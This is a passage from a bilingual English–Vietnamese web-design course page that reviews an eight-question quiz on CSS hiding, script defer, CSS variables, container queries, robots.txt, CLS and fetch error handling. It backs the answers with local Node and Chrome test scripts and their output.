href="/academy/courses/web-design/learn?lessonSlug=wed201c-d7-5-sang-react">Lesson A.5</a></td><td>You hunt for a bug in code that is correct</td></tr><tr><td>8</td><td>fetch and 404</td><td><a href="/academy/courses/web-design/learn?lessonSlug=wed201c-d7-5-sang-react">Lesson A.5</a></td><td>You think 404 lands in catch</td></tr></tbody></table>
<h3>Check the answers yourself with Node</h3>
<p>Questions 5, 6 and 8 each have a piece of Node that computes the answer, run against a small server on port 18711 on your own machine (no outside network, it shuts itself down). After running it you no longer have to trust the explanation, because the machine has answered. Save the code as <code>01-kiem-dap-an.mjs</code>. Note for English readers: the output labels are written in Vietnamese without accents so the output matches the saved <code>.txt</code> file: "Cau N" is question N, "khong" is no/not, "CAN CAI THIEN" is needs improvement, "TOT" is good, "KEM" is poor, "mang dut" is network down.</p>
<p>The code below is the core of question 8: one chain that checks <code>res.ok</code> and one that does not. The whole file (with questions 5 and 6) is in the folder <code>chay/wed201c-d7-7-quiz/</code>.</p>
<pre><code class="language-javascript">const goc = 'http://127.0.0.1:18711';
const ve = (d) =&gt; console.log('ve() nhan duoc:', JSON.stringify(d));

// A) khong kiem res.ok: 404 van di tiep vao ve()
await fetch(goc + '/api/khong-co').then((res) =&gt; res.json()).then(ve).catch((e) =&gt; console.log('catch chay:', e.name));

// B) co kiem res.ok: 404 roi vao catch
await fetch(goc + '/api/khong-co').then((res) =&gt; {
  if (!res.ok) throw new Error('HTTP ' + res.status);
  return res.json();
}).then(ve).catch((e) =&gt; console.log('catch chay:', e.message));</code></pre>
<p>Run it with the command below, then compare line by line with the "Real output" part:</p>
<pre><code class="language-bash">node 01-kiem-dap-an.mjs        # cau 5, 6, 8: may chu nho + cong thuc, khong can trinh duyet
node 10-do-chrome.mjs          # cau 1, 2, 3, 4, 6, 7: Chrome that (can cai Chrome; dat bien CHROME neu nam cho khac)</code></pre>
<div class="out">## Cau 5 - robots.txt khong phai khoa cua
1) ai cung doc duoc robots.txt: 200 - User-agent: * / Disallow: /thanh-toan-noi-bo/
2) client KHONG nghe robots.txt van vao duoc trang bi Disallow: 200 - TRANG NOI BO: danh sach don hang
3) trang kiem dang nhap o may chu, khong co the: 401 - chua dang nhap
4) trang kiem dang nhap o may chu, co the hop le: 200 - TRANG RIENG: da dang nhap

## Cau 6 - Core Web Vitals: anh khong khai bao kich thuoc gay chi so nao?
khoang dich = 286/800 = 0.3575 ; anh huong = 0.5
CLS mot lan xe dich = 0.1787 -&gt; CAN CAI THIEN
Co dinh bang width/height: dich 0px -&gt; CLS = 0 -&gt; TOT
Doi chieu: LCP 3.4 s -&gt; CAN CAI THIEN ; INP 620 ms -&gt; KEM

## Cau 8 - fetch va 404
A) KHONG kiem res.ok, goi /api/khong-co (404):
   ve() nhan duoc: {"loi":"khong tim thay"} | la mang: false
B) CO kiem res.ok:
   catch chay: HTTP 404
C) duong dung /api/viec (200):
   ve() nhan duoc: [{"id":1,"tieuDe":"Ve wireframe"},{"id":2,"tieuDe":"Viet CSS"}] | la mang: true
D) mang dut that (khong ai nghe cong 18799):
   catch chay: TypeError: fetch failed</div>
<div class="callout ok"><p><strong>The CLS formula (as web.dev computes it):</strong> CLS of one shift = <em>impact fraction</em> × <em>distance fraction</em>. Impact fraction = the part of the screen (viewport) area touched by the moving content; distance fraction = how far it moved, divided by the viewport height. Example: the content covers half the screen (0.5) and moves 286px in an 800px window (286/800 = 0.3575), so CLS = 0.5 × 0.3575 = 0.1787. Different image, different numbers, different CLS.</p></div>
<p>Reading the result: lines 1–2 of question 5 show that <code>robots.txt</code> can be read by anyone and the <code>Disallow</code>-ed page still answers 200 to a client that does not obey; only the page that checks a login on the server answers 401. In question 6, a 286px shift in an 800px-high window gives an example CLS of 0.1787, which is "needs improvement". Only the <strong>286px</strong> is a real Chrome measurement (part below); the window height of 800px and the impact fraction of 0.5 are my <strong>illustrative assumptions</strong>, so 0.1787 is a worked example, not a measured result, and not every image without size gives CLS ≈ 0.18. In question 8, part A shows the 404 flowing into <code>ve()</code> while <code>catch</code> never runs; part B, with <code>res.ok</code>, makes <code>catch</code> run; only part D (a really dead network) makes <code>fetch</code> reject by itself.</p>
<h3>See it in Chrome: six pages answer six questions</h3>
<p>Questions about the browser cannot be checked in Node, so I wrote real HTML pages and let Chrome measure them. Each page writes its result into a <code>&lt;pre id="ket"&gt;</code> tag at the bottom; open the file in the browser and you see that text. To look yourself with your eyes and DevTools:</p>
<div class="lz-map"><div class="lz-node"><span class="lz-badge">1</span><div class="lz-nbody"><div class="lz-ntitle">Question 1 — 02-an-hien.html</div><div class="lz-nsub">Open in Chrome, F12 → Elements. Four boxes hide the Delete button in four ways; look at the Computed tab of each button and try the Tab key. The result table is at the bottom of the page.</div></div></div><div class="lz-node"><span class="lz-badge">2</span><div class="lz-nbody"><div class="lz-ntitle">Question 2 — 03-script-thuong.html and 03-script-defer.html</div><div class="lz-nsub">Open each page, F12 → Console and Sources. The same file 03-app.js, only the word defer differs; look at the result line at the bottom.</div></div></div><div class="lz-node"><span class="lz-badge">3</span><div class="lz-nbody"><div class="lz-ntitle">Question 3 — 04-bien.html</div><div class="lz-nsub">F12 → Elements, select button A: the Computed tab shows a blue background-color; the Styles tab shows the .theme-red block with a red --brand. Two different colours show up in the same button.</div></div></div><div class="lz-node"><span class="lz-badge">4</span><div class="lz-nbody"><div class="lz-ntitle">Question 4 — 05-container.html</div><div class="lz-nsub">Four frames: two narrow 280px frames and two wide 700px frames. Way 1 (@media) turns both cards into rows; way 2 (@container) changes only the card in the wide frame. Try dragging the window below 400px to see way 1 change with the window.</div></div></div><div class="lz-node"><span class="lz-badge">6</span><div class="lz-nbody"><div class="lz-ntitle">Question 6 — 06-cls.html</div><div class="lz-nsub">Open it and read the result line at the bottom: the text under the image without declared size is pushed down 286px when the image appears, the other one moves 0px.</div></div></div><div class="lz-node"><span class="lz-badge">7</span><div class="lz-nbody"><div class="lz-ntitle">Question 7 — 07-module.html</div><div class="lz-nsub">Open by double-click (file://): F12 → Console shows a red error. Open through an http:// server (Live Server): the page runs and the text changes to "module DA chay".</div></div></div></div>
<p>The script tags of questions 2 and 7, and the CSS block of question 3, look like this:</p>
<pre><code class="language-html">&lt;!-- 03-script-thuong.html: parser dung lai o day --&gt;
&lt;script src="03-app.js"&gt;&lt;/script&gt;

&lt;!-- 03-script-defer.html: tai song song, chay sau khi parse xong --&gt;
&lt;script defer src="03-app.js"&gt;&lt;/script&gt;

&lt;!-- 07-module.html: phai mo qua http://, khong phai file:// --&gt;
&lt;script type="module" src="07-main.js"&gt;&lt;/script&gt;</code></pre>
<pre><code class="language-css">:root { --brand: #0b57d0; --btn-bg: var(--brand); }
.theme-red  { --brand: #c62828; }                         /* chi doi --brand */
.theme-red2 { --brand: #c62828; --btn-bg: var(--brand); } /* khai bao lai --btn-bg */
.btn { background: var(--btn-bg); color: #fff; padding: 8px 16px; }</code></pre>
<p>Run the automatic measurement (it needs Chrome; macOS uses the default path, on Windows or another machine set the environment variable <code>CHROME</code> to the chrome.exe file), then compare:</p>
<div class="out">## Cau 1 - 02-an-hien.html: bon cach an nut Xoa
hang 3 cach dau khung 72px khi nut con hien (de doi chieu)
display:none                    | hang 3 cach 40px | giu cho: khong | chuot bam duoc: khong co hop de bam | Tab/focus duoc: khong
opacity:0                       | hang 3 cach 72px | giu cho: CO    | chuot bam duoc: CO                  | Tab/focus duoc: CO
visibility:hidden               | hang 3 cach 72px | giu cho: CO    | chuot bam duoc: khong               | Tab/focus duoc: khong
opacity:0 + pointer-events:none | hang 3 cach 72px | giu cho: CO    | chuot bam duoc: khong               | Tab/focus duoc: CO

## Cau 2 - script thuong va script defer trong &lt;head&gt;
script thuong: document.getElementById("ds") luc 03-app.js chay =&gt; null - #ds chua duoc parse
script defer: document.getElementById("ds") luc 03-app.js chay =&gt; thay #ds (DOM da dung xong)

## Cau 3 - 04-bien.html: bien tro bien
Nut A: --brand = #c62828 | nen nut = rgb(11, 87, 208)
Nut B: --brand = #c62828 | nen nut = rgb(198, 40, 40)
Nut C: --brand = #0b57d0 | nen nut = rgb(11, 87, 208)

## Cau 4 - 05-container.html: media query hay container query
cua so (viewport) = 1000px, nguong = 400px
Cach 1 @media     | khung 280px | flex-direction: row
Cach 1 @media     | khung 700px | flex-direction: row
Cach 2 @container | khung 280px | flex-direction: column
Cach 2 @container | khung 700px | flex-direction: row

## Cau 6 - 06-cls.html: anh co / khong co width, height
Anh KHONG co width/height: doan van nhay tu y=34 xuong y=320 (dich 286px)
Anh CO width/height     : doan van nhay tu y=320 xuong y=320 (dich 0px)

## Cau 7 - 07-module.html: mo bang file:// va bang http://
file://  =&gt; module CHUA chay
http://  =&gt; module DA chay: Xin chao Cuong</div>
<div class="callout warn"><p>This is the result of one measurement in Chrome on my machine; the pixel numbers may differ a little on yours, but the <strong>conclusion</strong> (do the rows jump, can the button be clicked, does the module run) must be the same. Question 7 was measured in Chrome; other browsers may treat <code>file://</code> differently, so the rule at work stays: always open a module page through <code>http://</code>.</p></div>
<h3>Interviewers will ask</h3>
<p>Short OJT-interview questions this quiz prepares you for. Answer aloud in two sentences before reading the hint.</p>
<ol>
<li><strong>"How is <code>opacity: 0</code> different from <code>visibility: hidden</code>?"</strong> Both are invisible and keep their space. <code>opacity: 0</code> can still be clicked and focused with Tab (and a screen reader may read it); <code>visibility: hidden</code> cannot be clicked or focused. <code>display: none</code> also removes the space.</li>
<li><strong>"Why does a <code>fetch</code> that returns 404 still go into <code>.then</code>?"</strong> <code>fetch</code> rejects only when the network fails; an HTTP 404 is still a valid response. Check <code>res.ok</code> (or <code>res.status</code>) and throw yourself so that <code>.catch</code> runs.</li>
<li><strong>"Does <code>robots.txt</code> protect a page?"</strong> No. It is a public file that asks polite bots to skip paths, and anyone can read it or ignore it. Protection is a login checked on the server (401/403).</li>
</ol>
<h3>At the company</h3>
<div class="note-ct"><p>In code review, two things are caught again and again: an <code>&lt;img&gt;</code> without <code>width</code>/<code>height</code> (the page jumps, CLS goes up) and a <code>fetch</code> without a <code>res.ok</code> check (a 404 page silently becomes "data"). Reviewers write the same comment so often that many teams add it to a lint rule or a PR checklist. Do both before you open the pull request and your SWP391 reviewer has one less thing to say.</p></div>
<h3>🧪 Practice (15–20 min)</h3>
<div class="callout ok"><ol>
<li>Open the quiz and answer all 8 questions <strong>before</strong> running anything. Write your draft answers on paper.</li>
<li>Go to the folder <code>chay/wed201c-d7-7-quiz/</code> and run <code>node 01-kiem-dap-an.mjs</code>; compare questions 5, 6 and 8 with your answers.</li>
<li>Open <code>02-an-hien.html</code> in Chrome, press F12, go to the Elements tab, select the Delete button of each box in turn and tick/untick <code>visibility</code> in the Styles pane; press the Tab key to see which button gets focus.</li>
<li>Open <code>04-bien.html</code>, F12 → Elements, select button A, read <code>background-color</code> in the Computed tab and the <code>.theme-red</code> block in the Styles tab; then edit in Styles so that button A turns red by redeclaring <code>--btn-bg</code>.</li>
<li>For every wrong question, open the lesson in the table "When a question is wrong, where to go back" and read exactly that section for about ten minutes.</li>
</ol><p><strong>Done when:</strong> you have an 8-row right/wrong table with a lesson name to revisit for each wrong answer; <code>node 01-kiem-dap-an.mjs</code> prints the line <code>catch chay: HTTP 404</code> in part B; and button A in <code>04-bien.html</code> shows the background <code>rgb(198, 40, 40)</code> after your edit.</p></div>
<h3>🗂 Key terms</h3>
<div class="kv-grid"><div class="kv"><span class="k">defer</span><span class="v">Downloads the script in parallel and runs it after parsing ends; only works for scripts with src.</span></div><div class="kv"><span class="k">visibility: hidden</span><span class="v">The element is invisible, still takes space, cannot be clicked or focused.</span></div><div class="kv"><span class="k">custom property (CSS variable)</span><span class="v">A variable that starts with -- and is used with var(); resolved where declared, then inherited.</span></div><div class="kv"><span class="k">container query</span><span class="v">@container applies rules by the width of the container, not by the window.</span></div><div class="kv"><span class="k">robots.txt</span><span class="v">A public file that asks polite bots not to fetch some paths; it is not security.</span></div><div class="kv"><span class="k">CLS (Cumulative Layout Shift)</span><span class="v">A metric for content jumping unexpectedly; good when ≤ 0.1.</span></div><div class="kv"><span class="k">ES module</span><span class="v">A file that uses import/export, and must be opened through http://, not file://.</span></div><div class="kv"><span class="k">res.ok</span><span class="v">True when the status code is 200 to 299; fetch does not throw when it is false.</span></div></div>
<h3>📌 Summary</h3>
<ul>
<li>Hiding with CSS comes in three kinds: display:none drops the space, visibility:hidden keeps the space but locks interaction, opacity:0 keeps both space and interaction.</li>
<li>To let a script touch the DOM without blocking the page: <code>&lt;script defer src&gt;</code>; defer has no effect on an inline script.</li>
<li>A CSS variable that points to another variable is resolved where it is declared; @media measures the window, @container measures the container.</li>
<li>robots.txt is a public request to polite bots; real protection is a login checked on the server.</li>
<li>Images need width/height (or aspect-ratio) to reserve space and keep CLS low; lazy loading does not do that.</li>
<li>Open module pages through http://; fetch rejects only when the network fails, a 404 still "succeeds", so check res.ok yourself.</li>
</ul>
<a class="link-card" href="https://web.dev/articles/vitals" target="_blank" rel="noopener">
  <span class="lc-ico">📊</span>
  <span class="lc-body"><span class="lc-title">web.dev — Core Web Vitals</span><span class="lc-sub">The official definitions and thresholds of LCP, INP and CLS that question 6 relies on.</span></span>
</a><a class="link-card" href="https://developer.mozilla.org/en-US/docs/Web/CSS/CSS_containment/Container_queries" target="_blank" rel="noopener">
  <span class="lc-ico">📦</span>
  <span class="lc-body"><span class="lc-title">MDN — Container queries</span><span class="lc-sub">How to declare container-type and write @container, the basis of question 4.</span></span>
</a><a class="link-card" href="https://developer.mozilla.org/en-US/docs/Web/JavaScript/Guide/Modules" target="_blank" rel="noopener">
  <span class="lc-ico">🧩</span>
  <span class="lc-body"><span class="lc-title">MDN — JavaScript modules</span><span class="lc-sub">Why modules need a server and how import/export work, the basis of question 7.</span></span>
</a><a class="link-card" href="https://developer.mozilla.org/en-US/docs/Web/API/Fetch_API/Using_Fetch" target="_blank" rel="noopener">
  <span class="lc-ico">🌐</span>
  <span class="lc-body"><span class="lc-title">MDN — Using the Fetch API</span><span class="lc-sub">Why fetch does not reject on a 404 and how to check res.ok (question 8).</span></span>
</a><a class="link-card" href="https://datatracker.ietf.org/doc/html/rfc9309" target="_blank" rel="noopener">
  <span class="lc-ico">🤖</span>
  <span class="lc-body"><span class="lc-title">RFC 9309 — Robots Exclusion Protocol</span><span class="lc-sub">The official robots.txt specification: a request to crawlers, not access control (question 5).</span></span>
</a>
</div>
<div class="ml-vi">
<span class="eyebrow">WED201c · Nâng cao · Bài A.7 · Kiểm tra · ôn các bài A.2–A.5</span>
<h2>Kiểm tra phần nâng cao: tám câu để biết trình duyệt vẽ trang, CSS hiện đại, SEO và fetch đã vào đầu bạn chưa</h2>
<p class="lead">Tám câu tình huống phủ bốn bài dạy của chương 7 (A.2 tới A.5), mỗi bài hai câu và theo đúng thứ tự bài. Hãy trả lời bằng trí nhớ trước. Sau đó tự kiểm bằng hai cách: chạy một tệp Node tính ra đáp án, và để Chrome thật đo từng trang để chính trình duyệt trả lời bạn.</p>
<p>Các câu hỏi nằm ở phần quiz của hệ thống; trang này là "phòng chuẩn bị" và "phòng kiểm đáp án". Chương 7 là phần nâng cao, <strong>vượt giáo trình WED201c</strong> (không ứng với MOOC hay buổi FLM nào), nên đề TE ở trường hiếm khi hỏi thẳng; nhưng nó là nền để bạn làm đồ án SWP391, qua phỏng vấn OJT và học tiếp FER202. Bài này không dạy thêm gì mới: mọi câu chỉ dùng điều bốn bài A.2–A.5 đã dạy. Bài A.6 là lab và mốc dự án, bạn có thể làm trước hoặc sau bài kiểm tra này.</p>
<h3>Tự kiểm trước khi làm</h3>
<p>Nếu gật đầu được cả sáu dòng thì cứ làm. Dòng nào chưa chắc, hãy mở lại bài tương ứng khoảng mười phút.</p>
<ul>
<li>Tôi phân biệt được <code>display: none</code>, <code>visibility: hidden</code> và <code>opacity: 0</code> về chỗ chiếm, click và Tab (bài A.2).</li>
<li>Tôi biết script thường trong <code>&lt;head&gt;</code> chặn parser (bộ phân tích cú pháp), và <code>defer</code> chỉ có tác dụng khi có <code>src</code> (bài A.2).</li>
<li>Tôi biết biến CSS trỏ sang biến khác được tính tại nơi khai báo, và <code>@media</code> đo cửa sổ còn <code>@container</code> đo khung chứa (bài A.3).</li>
<li>Tôi nói được <code>robots.txt</code> là lời đề nghị công khai chứ không phải khoá cửa (bài A.4).</li>
<li>Tôi biết ảnh thiếu <code>width</code>/<code>height</code> gây CLS (Cumulative Layout Shift — dịch chuyển bố cục tích luỹ) và cách sửa (bài A.4).</li>
<li>Tôi biết trang module phải mở qua <code>http://</code>, và <code>fetch</code> không tự ném lỗi khi gặp 404 (bài A.5).</li>
</ul>
<div class="pitfall co-tieu-de"><p><strong>Bẫy — câu hay sai nhất: câu 3 (biến trỏ sang biến).</strong> Nhiều người đọc <code>--btn-bg: var(--brand)</code> như "luôn bằng --brand hiện tại". Sai: biến được tính ngay tại nơi khai báo (<code>:root</code>), nên khi bạn đổi <code>--brand</code> ở khối con, <code>--btn-bg</code> đã chốt màu cũ. Đo bằng Chrome: trong <code>.theme-red</code> biến <code>--brand</code> đọc ra <code>#c62828</code> nhưng nền nút vẫn là <code>rgb(11, 87, 208)</code>. Cách tránh: khai báo lại biến phụ thuộc trong cùng khối bạn đổi biến gốc.</p></div>
<div class="pitfall co-tieu-de"><p><strong>Bẫy — câu làm nhiều người bất ngờ: câu 1 (<code>opacity: 0</code> không phải "ẩn hẳn").</strong> Phần tử mờ về 0 vẫn chiếm chỗ, vẫn nhận click và vẫn Tab vào được. Cách tránh: cần ẩn mà giữ chỗ thì dùng <code>visibility: hidden</code>; cần ẩn và bỏ chỗ thì dùng <code>display: none</code>; cần chặn người dùng thật sự thì kiểm quyền ở máy chủ.</p></div>
<h3>Chương 7 trong một bức tranh</h3>
<div class="lz-flow"><div class="lz-step"><span class="lz-k">Bài A.2</span><span class="lz-t">Trình duyệt vẽ trang</span><span class="lz-d">Ẩn bằng CSS, script defer → câu 1, 2</span></div><div class="lz-step"><span class="lz-k">Bài A.3</span><span class="lz-t">CSS hiện đại</span><span class="lz-d">Biến CSS, container query → câu 3, 4</span></div><div class="lz-step"><span class="lz-k">Bài A.4</span><span class="lz-t">SEO và hiệu năng</span><span class="lz-d">robots.txt, CLS → câu 5, 6</span></div><div class="lz-step"><span class="lz-k">Bài A.5</span><span class="lz-t">Sang React</span><span class="lz-d">ES module, fetch → câu 7, 8</span></div></div>
<h3>Câu nào sai thì quay lại đâu</h3>
<table><thead><tr><th>Câu</th><th>Chủ đề</th><th>Mở lại</th><th>Dấu hiệu bạn nhớ sai</th></tr></thead><tbody><tr><td>1</td><td>Ẩn: display / visibility / opacity</td><td><a href="/academy/courses/web-design/learn?lessonSlug=wed201c-d7-2-trinh-duyet-ve">Bài A.2</a></td><td>Bạn nghĩ opacity:0 là "biến mất hẳn"</td></tr><tr><td>2</td><td>defer và thứ tự script</td><td><a href="/academy/courses/web-design/learn?lessonSlug=wed201c-d7-2-trinh-duyet-ve">Bài A.2</a></td><td>Bạn nghĩ async hay defer nội tuyến sửa được</td></tr><tr><td>3</td><td>Biến trỏ sang biến</td><td><a href="/academy/courses/web-design/learn?lessonSlug=wed201c-d7-3-css-hien-dai">Bài A.3</a></td><td>Bạn mong biến phụ thuộc tự đổi theo giá trị mới</td></tr><tr><td>4</td><td>@media và @container</td><td><a href="/academy/courses/web-design/learn?lessonSlug=wed201c-d7-3-css-hien-dai">Bài A.3</a></td><td>Bạn nghĩ @media biết thẻ đang nằm ở đâu</td></tr><tr><td>5</td><td>robots.txt không phải bảo mật</td><td><a href="/academy/courses/web-design/learn?lessonSlug=wed201c-d7-4-seo-hieu-nang">Bài A.4</a></td><td>Bạn nghĩ Disallow là khoá trang</td></tr><tr><td>6</td><td>CLS và width/height</td><td><a href="/academy/courses/web-design/learn?lessonSlug=wed201c-d7-4-seo-hieu-nang">Bài A.4</a></td><td>Bạn nghĩ lazy loading giữ chỗ</td></tr><tr><td>7</td><td>Module cần http://</td><td><a href="/academy/courses/web-design/learn?lessonSlug=wed201c-d7-5-sang-react">Bài A.5</a></td><td>Bạn đi tìm lỗi trong mã vốn đúng</td></tr><tr><td>8</td><td>fetch và 404</td><td><a href="/academy/courses/web-design/learn?lessonSlug=wed201c-d7-5-sang-react">Bài A.5</a></td><td>Bạn nghĩ 404 rơi vào catch</td></tr></tbody></table>
<h3>Tự kiểm đáp án bằng Node</h3>
<p>Câu 5, 6 và 8 có đoạn Node tính ra đáp án, chạy với một máy chủ nhỏ ở cổng 18711 trên máy bạn (không gọi mạng ngoài, chạy xong tự tắt). Sau khi chạy bạn không cần tin lời giải thích nữa, vì máy đã trả lời. Lưu mã thành <code>01-kiem-dap-an.mjs</code>. Lưu ý cho người đọc tiếng Anh: nhãn trong output viết tiếng Việt không dấu cho khớp tệp <code>.txt</code>: "Cau N" là câu N, "khong" là không, "CAN CAI THIEN" là cần cải thiện, "TOT" là tốt, "KEM" là kém, "mang dut" là mạng đứt.</p>
<p>Mã dưới đây là đoạn lõi của câu 8: một chuỗi có kiểm <code>res.ok</code> và một chuỗi không kiểm. Toàn bộ tệp (kèm câu 5 và 6) nằm trong thư mục <code>chay/wed201c-d7-7-quiz/</code>.</p>
<pre><code class="language-javascript">const goc = 'http://127.0.0.1:18711';
const ve = (d) =&gt; console.log('ve() nhan duoc:', JSON.stringify(d));

// A) khong kiem res.ok: 404 van di tiep vao ve()
await fetch(goc + '/api/khong-co').then((res) =&gt; res.json()).then(ve).catch((e) =&gt; console.log('catch chay:', e.name));

// B) co kiem res.ok: 404 roi vao catch
await fetch(goc + '/api/khong-co').then((res) =&gt; {
  if (!res.ok) throw new Error('HTTP ' + res.status);
  return res.json();
}).then(ve).catch((e) =&gt; console.log('catch chay:', e.message));</code></pre>
<p>Chạy bằng lệnh sau, rồi so từng dòng với phần "Output thật":</p>
<pre><code class="language-bash">node 01-kiem-dap-an.mjs        # cau 5, 6, 8: may chu nho + cong thuc, khong can trinh duyet
node 10-do-chrome.mjs          # cau 1, 2, 3, 4, 6, 7: Chrome that (can cai Chrome; dat bien CHROME neu nam cho khac)</code></pre>
<div class="out">## Cau 5 - robots.txt khong phai khoa cua
1) ai cung doc duoc robots.txt: 200 - User-agent: * / Disallow: /thanh-toan-noi-bo/
2) client KHONG nghe robots.txt van vao duoc trang bi Disallow: 200 - TRANG NOI BO: danh sach don hang
3) trang kiem dang nhap o may chu, khong co the: 401 - chua dang nhap
4) trang kiem dang nhap o may chu, co the hop le: 200 - TRANG RIENG: da dang nhap

## Cau 6 - Core Web Vitals: anh khong khai bao kich thuoc gay chi so nao?
khoang dich = 286/800 = 0.3575 ; anh huong = 0.5
CLS mot lan xe dich = 0.1787 -&gt; CAN CAI THIEN
Co dinh bang width/height: dich 0px -&gt; CLS = 0 -&gt; TOT
Doi chieu: LCP 3.4 s -&gt; CAN CAI THIEN ; INP 620 ms -&gt; KEM

## Cau 8 - fetch va 404
A) KHONG kiem res.ok, goi /api/khong-co (404):
   ve() nhan duoc: {"loi":"khong tim thay"} | la mang: false
B) CO kiem res.ok:
   catch chay: HTTP 404
C) duong dung /api/viec (200):
   ve() nhan duoc: [{"id":1,"tieuDe":"Ve wireframe"},{"id":2,"tieuDe":"Viet CSS"}] | la mang: true
D) mang dut that (khong ai nghe cong 18799):
   catch chay: TypeError: fetch failed</div>
<div class="callout ok"><p><strong>Công thức CLS (cách web.dev tính):</strong> CLS mỗi lần xê dịch = <em>impact fraction</em> (phần diện tích màn hình bị ảnh hưởng) × <em>distance fraction</em> (phần khoảng cách dịch so với chiều cao khung nhìn). Ví dụ: nội dung chiếm nửa màn hình (0,5) và dịch 286px trong cửa sổ cao 800px (286/800 = 0,3575) thì CLS = 0,5 × 0,3575 = 0,1787. Ảnh khác, số khác, CLS khác.</p></div>
<p>Đọc kết quả: dòng 1–2 của câu 5 cho thấy <code>robots.txt</code> ai cũng đọc được và trang bị <code>Disallow</code> vẫn trả 200 cho client không nghe lời; chỉ trang kiểm đăng nhập ở máy chủ trả 401. Ở câu 6, dịch 286px trên cửa sổ cao 800px cho CLS ví dụ 0,1787 là mức "cần cải thiện". Chỉ <strong>286px</strong> là số đo thật từ Chrome (phần dưới); chiều cao cửa sổ 800px và tỉ lệ ảnh hưởng 0,5 là <strong>giả định minh hoạ</strong> của mình, nên 0,1787 là ví dụ tính, không phải kết quả đo, và không phải ảnh nào thiếu kích thước cũng cho CLS ≈ 0,18. Ở câu 8, phần A cho thấy 404 vẫn chảy vào <code>ve()</code> và <code>catch</code> không chạy; phần B có <code>res.ok</code> thì <code>catch</code> chạy; phần D (mạng đứt thật) mới là lúc <code>fetch</code> tự reject.</p>
<h3>Xem bằng Chrome: sáu trang trả lời sáu câu</h3>
<p>Những câu nói về trình duyệt không thể kiểm bằng Node, nên mình viết trang HTML thật và để Chrome đo. Mỗi trang tự ghi kết quả vào một thẻ <code>&lt;pre id="ket"&gt;</code> ở cuối trang; bạn mở tệp bằng trình duyệt là thấy chữ đó. Để tự xem bằng mắt và DevTools:</p>
<div class="lz-map"><div class="lz-node"><span class="lz-badge">1</span><div class="lz-nbody"><div class="lz-ntitle">Câu 1 — 02-an-hien.html</div><div class="lz-nsub">Mở bằng Chrome, F12 → Elements. Bốn khung có nút Xoá bị ẩn bốn cách; xem tab Computed của từng nút và thử bấm Tab. Cuối trang là bảng kết quả.</div></div></div><div class="lz-node"><span class="lz-badge">2</span><div class="lz-nbody"><div class="lz-ntitle">Câu 2 — 03-script-thuong.html và 03-script-defer.html</div><div class="lz-nsub">Mở từng trang, F12 → Console và Sources. Cùng một tệp 03-app.js, chỉ khác chữ defer; xem dòng kết quả cuối trang.</div></div></div><div class="lz-node"><span class="lz-badge">3</span><div class="lz-nbody"><div class="lz-ntitle">Câu 3 — 04-bien.html</div><div class="lz-nsub">F12 → Elements, chọn nút A: tab Computed cho thấy background-color là xanh; tab Styles cho thấy khối .theme-red có --brand đỏ. Hai màu khác nhau trong cùng một nút.</div></div></div><div class="lz-node"><span class="lz-badge">4</span><div class="lz-nbody"><div class="lz-ntitle">Câu 4 — 05-container.html</div><div class="lz-nsub">Bốn khung: hai khung hẹp 280px và hai khung rộng 700px. Cách 1 (@media) làm cả hai thẻ thành hàng ngang; cách 2 (@container) chỉ thẻ trong khung rộng đổi. Thử kéo cửa sổ dưới 400px để thấy cách 1 đổi theo cửa sổ.</div></div></div><div class="lz-node"><span class="lz-badge">6</span><div class="lz-nbody"><div class="lz-ntitle">Câu 6 — 06-cls.html</div><div class="lz-nsub">Mở rồi đọc dòng kết quả cuối trang: đoạn chữ dưới ảnh không khai báo kích thước bị dời xuống 286px khi ảnh hiện, đoạn kia dời 0px.</div></div></div><div class="lz-node"><span class="lz-badge">7</span><div class="lz-nbody"><div class="lz-ntitle">Câu 7 — 07-module.html</div><div class="lz-nsub">Mở bằng bấm đúp (file://): F12 → Console có lỗi đỏ. Mở qua máy chủ http:// (Live Server): trang chạy, dòng chữ đổi thành "module DA chay".</div></div></div></div>
<p>Các thẻ script của câu 2 và câu 7, và khối CSS của câu 3, như sau:</p>
<pre><code class="language-html">&lt;!-- 03-script-thuong.html: parser dung lai o day --&gt;
&lt;script src="03-app.js"&gt;&lt;/script&gt;

&lt;!-- 03-script-defer.html: tai song song, chay sau khi parse xong --&gt;
&lt;script defer src="03-app.js"&gt;&lt;/script&gt;

&lt;!-- 07-module.html: phai mo qua http://, khong phai file:// --&gt;
&lt;script type="module" src="07-main.js"&gt;&lt;/script&gt;</code></pre>
<pre><code class="language-css">:root { --brand: #0b57d0; --btn-bg: var(--brand); }
.theme-red  { --brand: #c62828; }                         /* chi doi --brand */
.theme-red2 { --brand: #c62828; --btn-bg: var(--brand); } /* khai bao lai --btn-bg */
.btn { background: var(--btn-bg); color: #fff; padding: 8px 16px; }</code></pre>
<p>Chạy bộ đo tự động (cần Chrome; macOS dùng đường dẫn mặc định, Windows hay máy khác thì đặt biến môi trường <code>CHROME</code> trỏ tới tệp chrome.exe), rồi đối chiếu:</p>
<div class="out">## Cau 1 - 02-an-hien.html: bon cach an nut Xoa
hang 3 cach dau khung 72px khi nut con hien (de doi chieu)
display:none                    | hang 3 cach 40px | giu cho: khong | chuot bam duoc: khong co hop de bam | Tab/focus duoc: khong
opacity:0                       | hang 3 cach 72px | giu cho: CO    | chuot bam duoc: CO                  | Tab/focus duoc: CO
visibility:hidden               | hang 3 cach 72px | giu cho: CO    | chuot bam duoc: khong               | Tab/focus duoc: khong
opacity:0 + pointer-events:none | hang 3 cach 72px | giu cho: CO    | chuot bam duoc: khong               | Tab/focus duoc: CO

## Cau 2 - script thuong va script defer trong &lt;head&gt;
script thuong: document.getElementById("ds") luc 03-app.js chay =&gt; null - #ds chua duoc parse
script defer: document.getElementById("ds") luc 03-app.js chay =&gt; thay #ds (DOM da dung xong)

## Cau 3 - 04-bien.html: bien tro bien
Nut A: --brand = #c62828 | nen nut = rgb(11, 87, 208)
Nut B: --brand = #c62828 | nen nut = rgb(198, 40, 40)
Nut C: --brand = #0b57d0 | nen nut = rgb(11, 87, 208)

## Cau 4 - 05-container.html: media query hay container query
cua so (viewport) = 1000px, nguong = 400px
Cach 1 @media     | khung 280px | flex-direction: row
Cach 1 @media     | khung 700px | flex-direction: row
Cach 2 @container | khung 280px | flex-direction: column
Cach 2 @container | khung 700px | flex-direction: row

## Cau 6 - 06-cls.html: anh co / khong co width, height
Anh KHONG co width/height: doan van nhay tu y=34 xuong y=320 (dich 286px)
Anh CO width/height     : doan van nhay tu y=320 xuong y=320 (dich 0px)

## Cau 7 - 07-module.html: mo bang file:// va bang http://
file://  =&gt; module CHUA chay
http://  =&gt; module DA chay: Xin chao Cuong</div>
